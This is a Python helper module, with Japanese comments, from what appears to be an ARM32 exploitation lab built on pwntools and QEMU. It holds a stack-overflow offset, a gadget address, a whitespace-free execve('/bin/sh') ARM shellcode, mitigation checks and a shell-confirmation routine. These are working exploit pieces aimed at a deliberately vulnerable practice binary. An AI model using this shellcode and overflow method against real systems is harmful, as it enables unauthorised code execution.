"""armhf の共通部品（定数・起動・checksec の照合・シェルコード）。

`from .common import *` で使う。aarch64 の `levels_aarch64/common.py` と役割は同じだが、
ISA が違うので定数もシェルコードも別物。
"""
import json
import re
import subprocess
import time

from pwn import asm, context, flat, log, p32

context.clear(arch="arm", os="linux")

from armhfqemu import binary, process, spawn  # noqa: E402,F401

# ---- 題材の形（実測）--------------------------------------------------------
# `hello.c` の main は buf[256] を sp に取り、保存 lr は buf+260 にある。
# 260 バイトで `pop {r4, pc}` の pc を上書きできる（cyclic と gdb-multiarch で実測）。
OFF_PC = 260
# `bx sp` ガジェットのアドレス（-no-pie で固定）。ビルドしたら nm で照合する。
GADGET_JUMP_SP = 0x00010488
# ガジェットが飛ぶ先は「pc を pop した直後の sp」= buf+264。
OFF_SHELLCODE = OFF_PC + 4


def shellcode() -> bytes:
    """execve("/bin/sh", NULL, NULL) の ARM シェルコード（28 バイト）。

    scanf("%s") は空白（0x09-0x0d, 0x20）で入力を切るので、シェルコードのバイト列に
    その6値を含めてはいけない。素直に書くと `mov r7, #11` の即値が 0x0b になり、
    `mov r12, #8` のレジスタ番号が 0x0c になって切れる。そこで
    「3 + 8 = 11」を r7 に作り、余った命令で pc 相対オフセットを 0x0c からずらしている。
    全バイトが空白を含まないことは tests/test_levels_armhf_wiring.py が見ている。
    """
    return asm(
        """
        adr r0, binsh
        mov r7, #3
        add r7, r7, #8
        mov r3, r3
        mov r3, r3
        svc #0
    binsh:
        .asciz "/bin/sh"
        """
    )


def gadget_address() -> int:
    """ビルド済みバイナリから `armhf_jump_sp` のアドレスを読む（食い違いの検出用）。"""
    out = subprocess.run(
        ["arm-linux-gnueabihf-nm", binary("hello_armhf")],
        capture_output=True, text=True, check=True,
    ).stdout
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 3 and parts[2] == "armhf_jump_sp":
            return int(parts[0], 16)
    raise RuntimeError("armhf_jump_sp が hello_armhf に無い（make armhf した？）")


def elf_facts(name: str) -> dict:
    """readelf から relro / canary / nx / pie を読む（checksec の代替）。

    CI（GitHub の ubuntu-26.04 ランナー、両アーキ）では `checksec --output=json` が
    **ARM32 の ELF で exit 2** になる（実測。手元の 2.6.0 は読める）。ホストの
    ネイティブ・アーキ以外を扱えない版があるため、ここは readelf で自前に判定する。
    """
    path = binary(name)

    def run(*args) -> str:
        return subprocess.run(["arm-linux-gnueabihf-readelf", *args, path],
                              capture_output=True, text=True, check=True).stdout

    hdr = run("-hW")
    pie = "yes" if re.search(r"Type:\s+DYN", hdr) else "no"

    phdr = run("-lW")
    nx = "no"
    for line in phdr.splitlines():
        parts = line.split()
        if parts and parts[0] == "GNU_STACK" and len(parts) >= 2:
            flags = parts[-2]
            nx = "no" if "E" in flags else "yes"
            break
    has_relro = "GNU_RELRO" in phdr
    dyn = run("-dW")
    bind_now = "BIND_NOW" in dyn
    if not has_relro:
        relro = "no"
    else:
        relro = "full" if bind_now else "partial"
    canary = "yes" if "stack_chk_fail" in run("-sW") else "no"
    return {"relro": relro, "canary": canary, "nx": nx, "pie": pie}


def checksec(name: str) -> dict:
    """checksec --output=json を読み、読めない環境では readelf に落ちる。"""
    try:
        cp = subprocess.run(["checksec", "--file=" + binary(name), "--output=json"],
                            capture_output=True, text=True)
        if cp.returncode == 0 and cp.stdout.strip().startswith("{"):
            return list(json.loads(cp.stdout).values())[0]
        log.warning(f"checksec が {name} を読めない（rc={cp.returncode}）。readelf で代替する")
    except FileNotFoundError:
        log.warning("checksec が無い。readelf で代替する")
    return elf_facts(name)


def preflight(name: str, expect: dict) -> bool:
    """段階を実行する前に、ビルドの緩和策が台帳の期待値と一致するか見る。"""
    try:
        got = checksec(name)
    except Exception as e:                    # noqa: BLE001
        log.failure(f"checksec が読めない: {e}（make armhf した？）")
        return False
    ok = True
    for key, want in expect.items():
        have = got.get(key)
        if str(have) != str(want):
            log.failure(f"{name}: {key} が {have!r}（期待 {want!r}）")
            ok = False
    if ok:
        log.info(f"{name}: " + " ".join(f"{k}={got.get(k)}" for k in expect))
    return ok


def shell_after(io, marker: bytes, tries: int = 3) -> bytes:
    """シェルが起きるのを待って `echo <marker>` を送り、その出力を待つ。

    題材は `while (scanf("%s", buf) == 1)` なので、続けて2行送ると2行目は
    scanf に食われてシェルの入力にならない。EOF で main が戻るまで待つ必要がある。

    待つのは **marker（コマンドの出力）**。pty ではないので送った行は echo されず、
    `recvuntil(b"echo …")` で待つと必ず外れる。
    """
    time.sleep(0.35)
    got = b""
    for _ in range(tries):
        try:
            io.sendline(b"echo " + marker)
            got += io.recvuntil(marker, timeout=2)
            break
        except Exception:                      # noqa: BLE001
            continue
    return got


__all__ = [
    "OFF_PC", "OFF_SHELLCODE", "GADGET_JUMP_SP", "elf_facts",
    "shellcode", "gadget_address", "checksec", "preflight", "shell_after",
    "binary", "process", "spawn", "asm", "flat", "p32", "log", "time",
]
